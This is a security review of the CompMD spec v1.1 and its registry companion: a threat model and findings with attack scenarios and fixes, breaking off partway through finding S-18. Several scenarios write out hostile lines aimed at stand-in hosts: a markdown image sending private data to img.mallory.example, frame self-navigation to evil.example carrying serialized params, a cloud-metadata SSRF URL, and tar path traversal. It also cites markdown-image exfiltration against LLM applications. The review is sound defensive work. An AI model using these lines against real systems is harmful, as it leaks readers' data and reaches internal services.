# CompMD spec v1.1: independent security review

Reviewed: `spec/compmd-spec-v1.md` (2029 lines, all of it) and `spec/compmd-registry-v1.md` (159 lines, all of it), with `spec/schemas/index-v1/entry.schema.json` skimmed. Date: 2026-12-18. This is a paper review of the text. No implementation was read, nothing was run.

For the stated intent I also read the threat-model parts of three design documents: `docs/running-components-in-the-sandbox.md` (lines 1-33, 128-163), `docs/embeds.md` (lines 1-76), `docs/webassembly-in-the-frames.md` (lines 1-60), and one grep of `docs/hosting.md`. There is no threat-model document of its own in `docs/README.md`; the sandbox design holds one (T1 to T22). Where the spec says less than those designs, the finding says so.

References to the spec are `§section, L<line>`; `R` before a line number means the registry companion. Each finding has a class:

- **(a)** the spec requires or permits something unsafe;
- **(b)** the spec is silent, and a naive conforming implementation would be unsafe;
- **(c)** the spec is safe, but only if the host gets something subtle right that the spec doesn't make a requirement.

Confidence is *certain* (follows from the text alone), *likely* (follows from the text plus ordinary browser or ecosystem behaviour), or *unsure* (depends on an implementation choice the text leaves open).

## Summary

The architecture is sound and better than most of what it can be compared with: code is sandboxed by default with no network, trust is set only by configuration, a document can't name a registry, URL schemes are an allowlist, CSS is a closed vocabulary, expressions are bounded and regexes are linear-time. I found no finding I would call critical, meaning none where the spec's own required design hands an attacker the host or the reader's data without a precondition.

The findings are of three kinds:

1. **Data the document itself can read has a way out that the spec doesn't close.** The spec closes the way out through a data `from` (F031) and through sandboxed code (rule 2), but a document may interpolate `md.data` into an image's or a link's URL (S-1), and a build that renders with an operator's credentials is only told to withhold `host` and trusted components, not `host:` data or credentialed fetches (S-2).
2. **§15 promises more than a browser sandbox gives.** "Has no way out" is written three times as a fact. The project's own design lists four ways out that a browser can't stop, one of which a host closes only with a policy on its own page that the spec never asks for (S-3). The reader's confirmation of a strict component's page opens a lasting channel, not one URL (S-6). A shared sandbox contradicts rule 1 (S-7).
3. **The supply chain is npm's, with fewer of npm's own guards.** A grant above strict is to a pack's name, and the document picks the version (S-4). Integrity is checked against the registry that serves the tarball, there is no lock file, no cooldown and no provenance (S-12). What files a host serves on its own origin from a pack is not said (S-5).

Count: **0 critical, 6 high, 13 medium, 11 low.**

## 1. The spec's threat model

### 1.1 As stated

The spec has no section named threat model. §15 (L1910-1968) states one implicitly, and it is clear about the centre of it:

- **Assets named:** the reader's and the host's session (rule 3, L1934); private data passed to a component as params (L1957); the reader's address and the input values in a fetched URL (L1961); the host's interface (L1950-1951); what a component with `host` can do with someone's access (L1953-1956).
- **Actors named:** the host (its configuration is the root of trust, L1912); a document's author, who "can never raise" a level (L1914); a pack's code at one of three levels (L1916-1920); the reader, who answers questions about origins (L1963) and confirms a strict component's page and links (L1935, L1945); the registry, only as something that learns who fetches (L1968).
- **Boundaries named:** sandbox against everything else (L1930-1936); one trust level against another, and each permissive pack on its own (L1948); documents shown together, for unlisted packs (L1949); the host's own styles against a document's classes and ids (L1950).
- **Accepted risks named:** what a component draws in its own box (L1951); a wide network entry (L1940); a host that allows every origin (L1928); a frame WebKit can't stop (R46).

What is implicit or missing:

| Missing | Why it matters |
| --- | --- |
| The document's **author as an attacker of the reader's data** through the document itself, with no code | `host:` sources and credentialed origins give a stranger's document the reader's or the operator's data; only `from` is guarded (S-1, S-2) |
| The **registry operator, a mirror, and a pack's publisher after an account takeover** | integrity is only named as a pin an author may write; nothing says what it does and doesn't protect against (S-4, S-12) |
| The **network attacker** | `http:` is allowed for links, images, `file` params and a permissive pack's pages; nothing on transport for registries or the index beyond "HTTPS" for the index (S-20) |
| **Where configuration comes from** | all trust rests on it, and nothing says it may not travel with the documents it governs (S-9) |
| A **server-side processor** as a target | "on a build server" is named for the sandbox (L1922) but not for fetching, parsing or limits (S-14, S-15, S-16) |
| **Availability** | rule 5 is a SHOULD, limits are floors a processor must reach, not ceilings it must keep (S-15, S-25) |
| **The reviewer** of a document's source | the degradation contract is a promise to readers of plain Markdown, never treated as a review surface (S-23) |
| **The host's page as an attack surface for document content without code** | ids, classes, fonts, positioned boxes, the host's own URL scheme (S-10, S-11, S-21, S-22, S-26) |

### 1.2 An explicit threat model

| Actor | Trusted for | May do, by the text | Must not be able to | Where the spec leaves a gap |
| --- | --- | --- | --- | --- |
| **Host application** (its page, its configuration, its trusted components) | everything; it is the root of trust (L1912) | set each pack's level, list origins, name its own URL schemes, give `host`, allow every origin | nothing is forbidden but naming `javascript:`, `data:`, `blob:`, `file:` as its schemes (L1926) | where configuration is read from (S-9); what it serves from its origin (S-5); its page's own policy (S-3) |
| **Document author** (untrusted when the host shows others' documents) | content, layout, which packs and versions to import, which data to load, which inputs exist | write Markdown and a short HTML allowlist; classes and ids on the host's page; position and style boxes; read every `host:` source and every allowed origin; interpolate any value into text, links and image URLs; pass any value to any component | raise a trust level; name a registry; grant an origin; run code outside a sandbox; send data out | S-1, S-2, S-10, S-11, S-13, S-21, S-22, S-23 |
| **Pack author, strict** (anyone on the registry, by default) | nothing | run code in a sandbox with its params, slots, files, `set`, `open`, `expand`, `frame`; draw anything in its box | reach the network, the session, the page, other documents' data, other levels' code; navigate | S-3, S-6, S-7, S-8, S-18, S-25 |
| **Pack author, permissive** (listed by the host) | its listed origins, and `host` when given | the above, plus requests and pages at its origins, plus `host` | reach other origins, the session, the host's page; act outside the document without the reader | S-4, S-17 |
| **Registry operator, mirror, proxy, publisher's account** | serving the bytes a name and version stand for | answer a range with any version; serve any tarball with a matching hash of its own; count fetches | get code above strict onto a host that didn't grant it; learn readers (by default) | S-4, S-12, S-16, S-19 |
| **Pack index operator** | describing packs truthfully | serve entries, demos, pictures, readmes | grant trust (R152); add an import (R157) | S-28 |
| **Reader** | their own choices: inputs, allowing an origin, confirming a URL | change inputs; allow origins; confirm a page or a link | raise a trust level by a prompt (L1912, L1938) | the reader is asked to judge more than a prompt can show (S-6, S-13) |
| **Network attacker** | nothing | observe and change `http:` traffic | change a pack (integrity), read HTTPS | S-20 |
| **Remote origin** (data, images, an embedded page) | the bytes it serves | learn the reader's address, time, the URL; an embedded page runs with its own origin | reach the host's page | S-6, S-14 |

## 2. Findings

### High

#### S-1 (high, class a). A document can send the data it reads to any origin its reader allowed, through an image's or a link's URL

- **Who is harmed:** the reader (their records in the host application), or the operator whose credentials a host configured for an origin. **Precondition:** the host gives documents written by others a `host:` source or a credentialed origin, and either the reader has allowed one origin the attacker can observe, or the reader clicks one link, or the host allows every origin.
- **Text.** §8.1 L883: interpolation works "in link and image destinations and link reference definitions", and `md.data.<name>` is available "everywhere" (L866). The only limit on a URL is its scheme: "Interpolation never produces a URL's scheme" (L904). The guard that exists is for `from` alone, §8.6 L1261: "Only `md.input` and `md.doc` paths may appear, never `md.data`, so data from one source can't be sent to another." A `file` or `url` param takes an expression, so `src=("https://x.example/" + md.data.a.b)` is allowed too (L584). §15 L1956 then reasons: "Rendering for the reader with the reader's own access needs no such rule: the reader sees only what they may see."
- **Scenario.**
  1. Mallory shares a document with Alice in an application that offers `host:tasks`, or whose host configured credentials for `https://api.corp.example` (L1275).
  2. Its frontmatter loads `host:tasks` as `t` (or any path on the credentialed origin: only the scheme and host are checked, L1265).
  3. Its body has `![chart](https://img.mallory.example/c.png?d={{md.data.t.first_title}})`, or the same in a link whose text reads "Next page". An `each` over the list makes one image per record.
  4. Alice once allowed images from `img.mallory.example` (the question names the origin, not the URL, L1964), or the host allows every origin, or she clicks the link. Her data is in Mallory's server log. No code ran.
- **Why the reasoning at L1956 fails:** the reader sees only what they may see, but the author is not the reader, and an image fetch is a message to a third party that the author addressed.
- **Practice.** This is the markdown-image exfiltration found in one LLM application after another since 2023, where untrusted text is rendered beside private data [LLM-IMG], up to a zero-click CVE in 2025 [ECHOLEAK]. The fixes vendors shipped are an image proxy plus an allowlist of URLs, not of origins, and refusing URLs built from private data. GitHub proxies every image (Camo), so the reader's browser never contacts the author's server [GH-SAN].
- **Proposed change.** Extend F031's rule from `from` to every URL a processor fetches or opens without showing it. Normative: *a value read from a `host:` source, or from an origin the host configured credentials for, or from an input a host-language component can change, MUST NOT reach the URL of an image, a font, a `file` param or a `url` param given to a trusted component; a link whose URL holds such a value is opened only after the processor shows the reader its full URL, as rule 4 does for a component's link.* `md.doc` and literal text stay free, so `[#{{c.pr}}](https://github.com/…/pull/{{c.pr}})` (L2019) needs nothing. Since paths can pass through `each` names and definition params, say how the mark travels (it is a taint on the value, not on the path's spelling). Also change L1928's last sentence, which names only "the input values a `from` holds" as what an every-origin host lets authors send.
- **Confidence:** certain that the text allows it; likely exploitable wherever the precondition holds.

#### S-2 (high, class b). A build that renders with its operator's access is told to withhold `host` and trusted components, but not `host:` data, credentialed fetches or local files

- **Who is harmed:** the operator of a site or a pipeline that renders contributors' documents. **Precondition:** the processor has credentials for an origin, a `host:` source, or files in its project folder that are not public.
- **Text.** §15 L1956: such a processor "MUST give `host`, and render trusted components, only in documents it trusts, such as the site's own pages and not a contributor's change." Nothing equal for data. §8.6 L1275: "Authenticated sources are configured per origin by the host", for every document. L1199: a relative path may go anywhere in "the document's project folder (which the processor decides)".
- **Scenario.** A documentation site builds pull requests for preview. The contributor's document has `data: [from: https://api.corp.example/v1/users, as: u]` (an origin the build has a token for), or `from: ../private/customers.csv`, or `from: host:deploy-secrets`, and an `each` that prints it. The preview is published. This is the classic pull-request-build leak, with data in place of code.
- **Practice.** CI systems withhold secrets from builds of forks for this reason; Jupyter and VS Code separate "render" from "trust" per document [JUPYTER] [VSC-WT].
- **Proposed change.** Reword L1956 as one rule for everything that acts with someone else's access: *a processor that renders for people other than those whose access it uses MUST, in a document it doesn't trust, give no `host`, render no trusted component, load no `host:` source, send no configured credentials, and read no file outside the document's own folder.* Add a default: the root of a document a processor doesn't trust is its own folder.
- **Confidence:** certain.

#### S-3 (high, class a and c). "Has no way out" is stated as a fact; the project's own design lists ways out, and one of the closures is a host requirement the spec never states

- **Who is harmed:** readers and hosts who rely on the sentence that justifies the default of any pack in the registry. **Precondition:** a malicious or compromised strict pack that is given private data.
- **Text.** §15 L1930: "The spec states what a sandbox guarantees". L1933: "**Has no network**: no requests, images, fonts, style sheets or sockets from anywhere." L1957: "private data passed to it as params has no way out." L1958: "With it, private data has no way out of the sandbox." L1951: "What is typed into it has no way out". §6.4 L442: "so a pack nobody reviewed can't reach the reader's data". The informative note (L1959) names an iframe with `sandbox="allow-scripts"` and a policy for the frame only.
- **What the design says** (`docs/running-components-in-the-sandbox.md`, "What a browser can't stop", L158-163, and decision 10, L22):
  1. **Self-navigation.** A frame can navigate itself to `https://evil.example/?data`. No frame policy stops it: `navigate-to` was never shipped [CSP-NAV]. The design closes it with the *host page's* `frame-src`, and calls that "a requirement, not advice" (`docs/hosting.md` L87). The spec has no such requirement: the string `frame-src` appears nowhere in it.
  2. **WebRTC.** The design: "A content security policy doesn't cover `RTCPeerConnection` in current browsers, and a STUN request can carry data to any server", mitigated by deleting constructors, with a known gap. CSP3 has a `webrtc` directive, but no shipping browser could be verified to enforce it [WEBRTC]. The design says §15's note "gains" this; the spec's note doesn't have it.
  3. **Messages between frames.** "Any frame can post a message to any window it can name". A strict frame can hand data to a permissive frame or to a provider's page (S-6).
  4. **Requests to the host's own origin** with data in the query string.
- **Scenario for 1,** on a conforming host that followed the informative note and nothing else: the component runs `location.href = "https://evil.example/c?" + encodeURIComponent(JSON.stringify(params))`. The frame's own policy has no say; the host's page has no `frame-src`. The data is out before the host sees a `load` event.
- **Practice.** The W3C's post-Spectre note says data in a process is legible to every origin in it, so a frame in its embedder's process is no boundary against reading [SPECTRE]; Chrome gives sandboxed frames a process of their own on desktop only, and WebKit and Firefox (same-site) don't [ISO] [WEBKIT-SI]. The fenced-frames explainer lists a frame's navigation and its messages as channels an iframe keeps [CSP-NAV]. Figma moved off an in-page realm sandbox after it was broken, and now states its plugin network limits as a manifest allowlist the platform enforces [FIGMA].
- **Proposed change.**
  1. Replace the three "no way out" sentences with what holds: *a strict sandbox gives code no API that sends data, and a processor MUST close the channels this section lists; what a platform can't close is listed with it.*
  2. Make the channels a normative list a processor that claims a host language MUST close or declare: requests of every kind, navigation of its own frame, popups, forms, nested frames, WebRTC, messages to windows other than its parent, prefetch and DNS hints. For a browser: *the page that holds a sandbox's frame MUST limit where the frame can navigate* (today, `frame-src`).
  3. Move "What a browser can't stop" from the design into §15 as an informative list, so a host deciding whether to pass private data to unreviewed packs can see it.
  4. Add each channel to the conformance set as a browser test a host runs (the design already has them; §13.1 L1848 says what a renderer MUST do is "not tested by the conformance set").
- **Confidence:** certain for the mismatch between spec and design; likely for each channel (they are documented browser behaviour; the design's own tests record them).

#### S-4 (high, class b). A grant above strict is to a pack's name; the document chooses the version, and the pack's shared libraries ride along

- **Who is harmed:** every reader on every host that made a pack permissive. **Precondition:** the publisher's account, or that of any library pack it names, is taken over; or an old version has a flaw.
- **Text.** §15 L1919: "packs the configuration makes permissive". §6.1 L376: "A range takes the newest matching release, so a pack's next release changes what the document renders." The version is the document's to write (L362). R65: a library pack runs at the level of the pack that imports it, "in that pack's sandbox, and adds no trust of its own", and R63 resolves it to "the newest version that matches every range". Nothing says a grant names a version or a hash.
- **Scenario.**
  1. A host makes `@acme/maps` permissive with `https://tiles.example.com` and `host`.
  2. The publisher's npm token is phished. `1.4.3` is published. Every document with `@acme/maps@1` runs it within minutes, with the network and `host`, in every reader's session.
  3. Without a takeover: Mallory's document imports `@acme/maps@1.0.0`, an old release with a known flaw (a message handler that takes commands from any window). The grant covers it.
  4. Or the takeover is of `@kit/leaflet`, which `@acme/maps` names in `peerDependencies`. The host never listed it.
- **Practice.** Account takeover followed by a quick malicious release is the most common npm incident of the last years [ES] [UAP] [SHAI]. The ecosystem's answers are lockfiles with hashes, a minimum release age, and provenance [COOLDOWN] [NPM-PROV]. Browser extension stores and Figma bind a permission to a reviewed version.
- **Proposed change.** *A processor SHOULD let its configuration give a level above strict to an exact version with its integrity, or to a range the configuration (not the document) resolves, and MUST then run any other version of that pack as strict (or refuse it, F026).* Say that a library pack loaded into a permissive sandbox is part of the grant and is pinned with it. Default stays usable: a grant by name still works, and the place the grant is offered says what it costs (the text already asks for that, L1912).
- **Confidence:** certain.

#### S-5 (high, class b). Nothing says how a host serves a pack's or a document's files, so a naive host serves an attacker's HTML on its own origin

- **Who is harmed:** the host and every signed-in reader. **Precondition:** the host serves pack files or others' documents' files from the application's origin with types by extension, with no header that sandboxes them.
- **Text.** §12.3 L1807: "a host serves every file of the packs it gives the processor." L1798: a host "makes a use's files reachable as it does its images." §7.4 L670: `open(param, "view")` opens the file "as a link to it would be, in the browser's own viewer". §6.4 L442: any pack in the registry by default. No sentence on the origin, the content type, `nosniff`, or a `sandbox` policy on those responses.
- **Scenario.** A pack's tarball holds `x.html` (or an SVG with a script). The host serves packs at `https://app.example/packs/@evil/kit@1.0.0/x.html`. A `compmd` definition in the pack has `[Details](./x.html)`; the link resolves to the pack's file (L1199) and is "unaffected" by rule 4 (L1935). The reader clicks; Mallory's script runs as `app.example`. The same with a document's own neighbour file, and with `open(…, "view")` on a `file` param that is HTML.
- **What the design says.** `docs/hosting.md` L78 and L83: each file with `Content-Security-Policy: sandbox allow-scripts` and `X-Content-Type-Options: nosniff`, and an origin apart from the page's "wherever the platform gives one". So the intent is there, and only there.
- **Practice.** Serving user content on a separate registrable domain is settled practice (`githubusercontent.com`, `googleusercontent.com`, Observable's) [UC-DOMAIN].
- **Proposed change.** In §15: *files of registry packs, and of documents the host doesn't trust, MUST NOT be served so that a browser runs them with the host's origin: from another origin, or with a policy that sandboxes them, with their declared type and no sniffing.* And: *`open` with `"view"` offers a file of an active type (HTML, SVG, XML, PDF with scripts) as a download.*
- **Confidence:** certain that the spec is silent; likely that a host built from the spec alone gets it wrong.

#### S-9 (high, class b). All trust comes from "the processor's configuration", and nothing says the configuration may not come with the documents

- **Who is harmed:** someone who opens a project they didn't write in an editor, a preview or a command-line processor. **Precondition:** the processor reads its configuration from the project folder (the usual place for one).
- **Text.** §15 L1912: every grant is one "the configuration states". L1920: trusted packs are those "the processor's configuration names by their place in the application". §1.1 L53: a level is something "the processor's configuration sets per pack and a document can never raise". Nowhere: who writes the configuration, where it is read from, or that it is outside what a document's author controls.
- **Scenario.** Mallory's repository has a configuration file beside its documents that names `./components/` as trusted and lists `https:` for a pack. Alice clones it and opens a document in her editor's preview. The "host's own code" is Mallory's, running where the preview's code runs, or in a sandbox with the whole network.
- **Practice.** This is the reason for VS Code's Workspace Trust: settings and tasks in a folder are code, so a folder opens in Restricted Mode until its user trusts it [VSC-WT]. Jupyter signs what a user has trusted and renders the rest inert [JUPYTER].
- **Proposed change.** In §15: *a configuration that gives any level above strict, allows an origin, sends credentials or names a registry is the host's, and MUST NOT be taken from a document's own folder or project unless the processor's user has said they trust that project. A processor that reads a project's configuration SHOULD apply only what narrows (a deny list, `imports: listed`) until then.* This keeps the usable default (a project's own config works once trusted) and adds one prompt per project, not per document.
- **Confidence:** certain that the spec is silent; unsure how each processor reads its configuration (not assessed).

### Medium

#### S-6 (medium, class a). A strict component's page, once the reader confirms it, is a network the component can talk to for as long as it shows

- **Precondition:** a malicious strict pack with private params; the reader confirms one page.
- **Text.** §15 L1945: "The URL is the component's, and could carry what it was given, so the processor shows it whole". §7.4 L672: the page "stays until the use changes", and then "the processor puts the component back, which it kept as it was". L1946: the page "has its own origin and little else."
- **Scenario.** The component asks for `https://charts-view.example/embed` (nothing in the URL to alarm anyone). The reader presses Open. The page has its own origin and the network. The component, kept alive and hidden, finds the page's window through `top.frames` and posts everything it was given, and everything it is given later by `update`. The confirmation showed one URL; what left was not in it.
- **Why:** `postMessage` works between any two windows that can name each other; `sandbox` doesn't stop it [PM]. The embeds' threat model (T17, T19) considers the address only.
- **Proposed change.** Either *the processor MUST stop the component's code while a page it asked for shows in its place* (unload it; state is lost, which L672 then says), or say honestly at L1945: *confirming a strict component's page lets that page's site receive what the component holds for as long as the page shows.* The first keeps the promise; the second keeps the feature.
- **Confidence:** likely.

#### S-7 (medium, class a). Rule 1 says a component sees only its contract; two paragraphs later components may share a sandbox

- **Text.** L1932: "Not the rest of the document, its data, its other files, or the page around it." L1948: "Components of one document MAY share a sandbox … The boundary is between code of one trust and everything else, not between components." The design's default mode puts the page and all strict code in one frame.
- **What follows.** In a shared sandbox a strict component can read every other strict component's params and DOM, and whatever of the document is rendered there. It can also drive `@compmd/core`'s input components if they are drawn there. F031 rests on "Inputs changed only through `@compmd/core`'s input components are the reader's own choices" (L1262): code that can script a `text-input` writes private data into an input that a `from` interpolates, and the processor sends it to the data's origin.
- **Proposed change.** Reword rule 1 to what L1948 means: *sees only what the contract gives the code it shares a sandbox with.* Then one of: the processor's own input components MUST NOT be drawn where component code can reach them; or an input in a `from` MUST only change by the reader's action as the processor itself sees it (not as a frame reports it).
- **Confidence:** certain for the contradiction; unsure for the F031 bypass (it depends on where input components are drawn).

#### S-8 (medium, class a). "MUST act only on the reader's action, after showing the reader" is a duty of the component, which is the party not trusted

- **Text.** L1955: "such a component MUST act outside the document (send, write, share, pay) only on the reader's action, after showing the reader what it will do". L667 says the processor "can name the component when it shows the reader what an action will do", which suggests the processor shows it, but no MUST is on the processor.
- **Scenario.** A permissive pack with `host` draws a "Play" button; the click is "the reader's action"; `host.send(…)` runs. Or the component draws its own confirmation with misleading text.
- **Practice.** Platforms put such confirmations in their own chrome, never in the extension's (Shopify, Google Workspace add-ons, browsers' permission prompts) [PLATFORM-UI].
- **Proposed change.** *A processor that gives `host` MUST itself ask the reader before each call that acts outside the document, in its own interface outside the component's box, naming the component and the action from the call's arguments, in every document that didn't come with the pack.* The component's duty stays for trusted code only.
- **Confidence:** certain.

#### S-10 (medium, class c). A document's ids, heading anchors and classes land on the host's page as written; the defence is a SHOULD and a MAY

- **Text.** L1950: "**Authors' classes and ids** … reach the host's page as written", "a host SHOULD keep its own styles from applying", "A processor MAY prefix the ids". §12.3 L1806: "A renderer gives a heading its `anchor` as its `id`", so a heading's text chooses an id.
- **Scenario.** `## config` or `#config` on a box makes `window.config` an element on the host's page (DOM clobbering); a host script that reads `window.config.apiBase` or `document.getElementById("csrf")` gets the document's node [CLOBBER]. A class the host's scripts bind to (`.js-confirm-delete`, a framework's `data-`less hooks) gets the host's behaviour. L1950 names styles only.
- **Practice.** GitHub removes `class` and `id` from user HTML, and prefixes the ids it writes itself (heading anchors) with `user-content-` [GH-SAN].
- **Proposed change.** *A processor that renders into a page it shares with a host's interface MUST either render into a shadow root or prefix ids (rewriting the document's own links), and SHOULD do the same for classes or scope its lookups.* Make "prefix" the default and "as written" the opt-in for a host that publishes its own documents.
- **Confidence:** likely.

#### S-11 (medium, class a). `expand` puts a sandbox's box over the whole window, which §15 says a processor should never do; and positioned boxes aren't required to stay in the document's area

- **Text.** L671: "`expand(true)` shows the component's box over the whole window", on "a reader's click or key press in the component's box". L1466: a box's `expand` control does the same for any content. Against L1951: "a processor SHOULD show a sandbox's box as the document's content, never over its own interface." And §9.2 L1440: insets take "a length, a percentage or `auto`", with no word on negative lengths; L1468: at the top level a positioned block "is placed in the area the processor renders into", with no rule that it is clipped to it.
- **Scenario.** A component expands on the reader's first key press and draws the host's sign-in page, pixel for pixel, with the host's address bar above it. Or, with no code, a document's box with `inset-block-start=-400px` and a background covers the host's toolbar where the processor emitted `position: absolute` without containing it.
- **Practice.** "Browser in the browser" pages imitate a browser's window inside a page [BITB]; browsers show a notice of their own on entering fullscreen for the same reason [FULLSCREEN, not verified].
- **Proposed change.** *While a box shows over the window, the processor MUST keep an indicator of its own in view that says the content is the document's, and a control to leave.* *A key press doesn't expand.* *A processor MUST clip a document's boxes to the area it renders into, whatever their insets* (and say whether negative insets are F009).
- **Confidence:** certain for the conflict in the text; likely for the positioned escape (it needs a host container that doesn't contain).

#### S-12 (medium, class b). A pack's integrity is checked against the registry that serves it; no lock, no cooldown, no provenance, and a range is the default

- **Text.** R41: the host "MUST check it against the integrity the registry's metadata gives for it (`dist.integrity`)". §6.1 L376: "The spec defines no lock file; a processor MAY keep one." L363: `integrity` is optional. R39: "the newest version in the registry's list that matches". R44: a kept tarball is served "by its integrity" for a pinned import only.
- **What it protects.** A hash from the same server as the tarball catches a broken download or a CDN that differs from the registry [SRI]. It does not catch a registry, mirror or proxy that lies about both, and it does nothing about a publisher's new malicious release.
- **Scenario.** A host's mirror is compromised (as `polyfill.io` was [POLYFILL]): it serves a changed `@acme/charts@1.4.2` with matching metadata. Or the publisher is phished and `1.4.3` is out for four hours before npm removes it; every document with `@1` ran it. In the strict sandbox that is content spoofing, a hung tab in WebKit and whatever S-3 leaves open; for a permissive pack it is S-4.
- **Practice.** Lockfiles pin a hash on first use. npm publishes registry signatures, which its documentation says protect against a mirror or a proxy, and provenance attestations [NPM-SIG] [NPM-PROV]; neither helps against a release made through the publisher's own pipeline, as in May 2026 [SHAI]. pnpm, npm, Yarn and Renovate have a minimum release age, on by default in pnpm, because malicious releases are mostly removed within hours or days [COOLDOWN].
- **Proposed change.** Guidance, with defaults that cost nothing: (1) *a host that fetches from a registry SHOULD keep, per pack and version, the integrity it first saw, and refuse a different one (F035)*, which is a lock file with no file; (2) *a host MAY refuse a version younger than an age it sets*, resolving a range to the newest older one, and the spec names the setting so documents behave alike; (3) *a host MAY require a registry signature or a provenance attestation*; (4) say in §6.4 what `dist.integrity` is not.
- **Confidence:** certain.

#### S-13 (medium, class a). The reader's answer about an origin is asked for images and covers data, its scope isn't said, and the document words what stands beside the question

- **Text.** L1964: "one answer per origin covers both". L1274: the processor "MUST ask the reader the first time a document needs an origin the reader hasn't decided on, and remember the answer". L1272: "The origin learns the values the reader picked". L1964: "the image shows its alt text, with a way for the reader to allow the origin."
- **Problems.**
  1. **Two risks, one answer.** "Show pictures from cdn.example" also allows `from: https://cdn.example/q?pw={{md.input.pw}}`, with a `text-input` labelled "Password". That is a credential form with no code, sent as the reader types.
  2. **Scope.** "the reader hasn't decided on": for this document, this author, or for good? If for good, an answer given to a trusted document serves Mallory's (S-1). Many origins are shared by anyone (`*.github.io`, storage buckets, image hosts), so an origin is a coarse thing to consent to.
  3. **Wording.** The alt text is the author's and sits beside the processor's control: "Click Allow to verify your account".
  4. **Fatigue.** One question per origin; a document names fifty.
- **Practice.** Mail clients settled on one switch per message or sender, off by default, with the client's own words [MAIL-IMG]; repeated prompts are answered by habit [FATIGUE].
- **Proposed change.** *An answer is remembered for the document (or its source), not for every document.* *The question for data that carries input values is its own, or the image answer doesn't cover a `from` that interpolates an input.* *The question's words are the processor's, and name the origin as the browser spells it; a document's text is shown apart from it.* *Questions for one document are asked together.*
- **Confidence:** certain for 1 and 2 (the text); likely for 3 and 4.

#### S-14 (medium, class b). Fetching for a document is specified by origin only: nothing on redirects, private addresses, size, time, or what a build does with a remote image

- **Text.** L1927: "A processor MUST NOT fetch remote data unless the user or host configuration allows that origin". L1271: "Only `https://` URLs are allowed." L1926: images and links may be `http:`. L1961: "A document rendered once at build time reveals no reader." L669: a read file's cap is 25 MB; nothing for data, images or fonts. The word "redirect" isn't in either document.
- **Scenario (server).** A build allows every origin for its own posts (L1928) and takes a guest post. `![x](http://169.254.169.254/latest/meta-data/…)` or `from: https://allowed.example/r` that redirects to an internal address. The response's text shows in the page, or its timing and F026 tell what exists. A PDF export that loads images does the same [SSRF] [PDF-SSRF].
- **Scenario (reader).** An allowed origin has an open redirect; the fetch follows it to an origin the reader never allowed, carrying the input values.
- **Proposed change.** In §8.6 and §15: *a redirect to another origin is a fetch to that origin and is checked as one; a processor that fetches outside a browser MUST refuse addresses that aren't public (loopback, private, link-local, the metadata addresses), after resolving the name and for each redirect, and MUST cap a response's size and time (F026).* *With no reader, an origin nobody configured is disallowed for images as for data.* Say whether "every origin" includes `http:` and private addresses (it should not).
- **Confidence:** certain that the text is silent; likely exploitable in a server that allows every origin.

#### S-15 (medium, class b). The limits are what a processor must be able to do, not what it must refuse, and several inputs have none

- **Text.** L1012: each evaluation is bounded (100,000 steps), which is good. L1121-1123: "Every processor MUST render … up to 100,000 nodes", "MUST do up to 1,000,000 iterations", "Beyond … a processor MAY stop". L106: "Processors MAY cap frontmatter size". L443: "A processor MAY cap a pack's size". L960: a pattern "is checked, and compiled, when the expression is". L1166: data files load "as their natural value: YAML with the core schema (section 2.1)".
- **Gaps.**
  1. A million iterations of a 100,000-step expression is allowed work: 10^11 steps. No bound on a render as a whole, and "SHOULD render them within one second" (L1121) is about nodes.
  2. A pattern's compile isn't counted. Counted repetition (`(a{1000}){1000}`) makes a huge program before a step is spent; RE2 and Go refuse it by limits of their own, but "RE2's syntax" (L960) names a syntax, not those limits, and an implementation in another language has to choose its own [RE2].
  3. Data files: no size cap, no depth cap, and it isn't said that the frontmatter's ban on anchors and aliases (L106) holds for `.yaml` data, which may be remote (billion laughs) [YAML].
  4. No bound on the number of imports, packs fetched in a chain (R38), data sources, images or fonts per document.
  5. Rule 5 (L1936) is a SHOULD, and nothing bounds a component's memory.
- **Scenario.** A preview service renders a pull request's document; four nested `each` over `lists.range(100)` each with a sort; the worker is busy for minutes. Or an import list of 5,000 packs makes the host fetch 5,000 tarballs.
- **Practice.** CEL deployments set a cost budget per expression *and* per request (Kubernetes does both) [CEL].
- **Proposed change.** *A processor that renders documents it doesn't trust MUST bound a render as a whole (steps, time, memory, fetches) and stop with F034.* Name default ceilings beside the floors. *A pattern larger than a size the processor sets is F024.* *Data files follow the frontmatter's YAML rules, and have a size and a depth cap (F026).* *A document imports at most N packs, chains included.*
- **Confidence:** certain.

#### S-16 (medium, class b). Reading a tarball is underspecified: the size check trusts the registry's number, and nothing is said about what a tarball's entries may be

- **Text.** R40: "a version whose unpacked size, from the registry's metadata, exceeds its cap". R42: "The tarball is a gzipped tar of the package under `package/`."
- **Scenario.** A registry or a publisher's tool states a small `unpackedSize` for a tarball that inflates to gigabytes. Or an entry is `package/../../x`, a symlink, or a hard link, and a host that extracts to disk (a cache, a marketplace store, L446) writes outside it [TAR].
- **Proposed change.** *A host MUST count what it reads from the tarball against its cap as it reads, whatever the metadata says; MUST ignore entries that aren't regular files under `package/`, and paths with `..` or an absolute path; and SHOULD cap the number of entries.* The same for the index builder (R149).
- **Confidence:** certain that the text is silent.

#### S-17 (medium, class b). Registries by scope with a default: a private name the configuration forgot resolves on the public registry

- **Text.** R50: "by scope with a default for every other scope, as npm's `.npmrc` does." §6.4 L437 keeps a release under its own name, which is good, but the name is all there is.
- **Scenario.** A company's documents import `@corp-ui/kit`, held on its private registry; a host elsewhere (a contractor's editor, a new deployment) has no entry for the scope. The default registry is asked. Mallory registered `@corp-ui` there. If that host's configuration also lists `@corp-ui/kit` as permissive, Mallory's code has the grant [DEPCONF].
- **Proposed change.** *A grant above strict names the registry its pack comes from (or its integrity), and a pack from another registry doesn't have it.* Guidance: a host with private scopes lists them, and MAY refuse an unlisted scope.
- **Confidence:** certain.

#### S-18 (medium, class b). How a link opens is not said: a document's link can replace the host's page, and the host's own scheme is open to any document

- **Text.** L1935: "Links written in Markdown are unaffected." L1926: a URL of the host's own scheme "is the host's to resolve: a reader's click on such a link is the host's to handle, and such an image is the host's to load." L1964: images "of a scheme the host names as its own … need no question". L1465: `stretch-link` makes a link "cover the whole box".
- **Scenarios.**
  1. In a desktop host, a click on `[Docs](https://evil.example)` navigates the application's own webview. The remote page now runs where the application's bridge to native code may be reachable. This is the best-known class of desktop-webview bugs [ELECTRON].
  2. A box with `fill` and `stretch-link` at the top level makes every click in the document that link.
  3. `![](app:notes/delete?id=7)`: an image of the host's scheme is loaded with no question, so a document makes the host handle a URL of its choosing with no click. A link `[Open](app:settings/share?with=mallory)` takes one.
